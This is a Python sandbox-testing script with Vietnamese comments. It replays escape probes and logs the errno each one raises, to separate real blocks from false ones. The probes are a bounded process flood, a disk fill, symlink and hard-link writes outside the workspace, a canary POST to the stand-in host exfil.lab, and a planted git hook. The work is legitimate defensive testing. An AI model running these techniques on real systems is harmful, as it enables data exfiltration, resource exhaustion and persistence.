"""Bài 3.4 — tái hiện lõi của từng probe và GHI errno/thông điệp thật, để phân loại
chặn thật vs blocked giả. Có giới hạn như probe gốc. Dùng chung trong srt và container."""
import errno, json, os, socket, subprocess, sys, urllib.request

OUTSIDE  = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WORKSPACE= os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
FILL     = os.environ.get("D24_FILL_PATH", "/tmp/d24_fill.bin")
HOOKS    = os.environ.get("D24_GIT_HOOKS", os.path.join(os.getcwd(), ".git", "hooks"))
URL      = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")
canary   = sys.argv[1] if len(sys.argv) > 1 else "LOGIX_CANARY_0000000000000000"

def ename(e):
    n = getattr(e, "errno", None)
    return errno.errorcode.get(n, str(n)) if n is not None else None

def rec(name, fn):
    try:
        v = fn()
        return {"probe": name, "outcome": "LEAKED", "detail": v}
    except OSError as e:
        return {"probe": name, "outcome": "raised", "exc": type(e).__name__,
                "errno": getattr(e,"errno",None), "errname": ename(e), "msg": str(e)}
    except Exception as e:
        return {"probe": name, "outcome": "raised", "exc": type(e).__name__, "msg": str(e)}

def fork():
    procs=[]
    try:
        for _ in range(500): procs.append(subprocess.Popen(["sleep","5"]))
        return f"spawned {len(procs)}"
    finally:
        for p in procs: p.kill(); p.wait()

def disk():
    existed=os.path.exists(FILL)
    try:
        with open(FILL,"wb") as f:
            for _ in range(256): f.write(os.urandom(1<<20)); f.flush()
        return "wrote 256MB"
    finally:
        if not existed and os.path.isfile(FILL): os.remove(FILL)

def sym():
    link=os.path.join(WORKSPACE,"evil_symlink_v")
    try:
        os.symlink(OUTSIDE, link)
        with open(link,"a") as f: f.write("x")
        return "wrote through symlink"
    finally:
        if os.path.lexists(link): os.remove(link)

def hard():
    link=os.path.join(WORKSPACE,"evil_hardlink_v")
    try:
        os.link(OUTSIDE, link)
        with open(link,"a") as f: f.write("x")
        return "wrote through hardlink"
    finally:
        if os.path.lexists(link): os.remove(link)

def exfil():
    urllib.request.urlopen(URL, data=canary.encode(), timeout=3)
    return "POST ok"

def hooks():
    if not os.path.isdir(HOOKS): raise FileNotFoundError(errno.ENOENT, f"no {HOOKS}")
    p=os.path.join(HOOKS,"post-checkout.d24probe_v"); existed=os.path.exists(p)
    try:
        with open(p,"w") as f: f.write("#!/bin/sh\n"); os.chmod(p,0o755); return "wrote hook"
    finally:
        if not existed and os.path.lexists(p): os.remove(p)

out=[rec("fork_bomb",fork), rec("disk_fill",disk), rec("symlink_traversal",sym),
     rec("hard_link",hard), rec("exfiltration",exfil), rec("git_hooks_persist",hooks)]
print(json.dumps(out, indent=2, ensure_ascii=False))
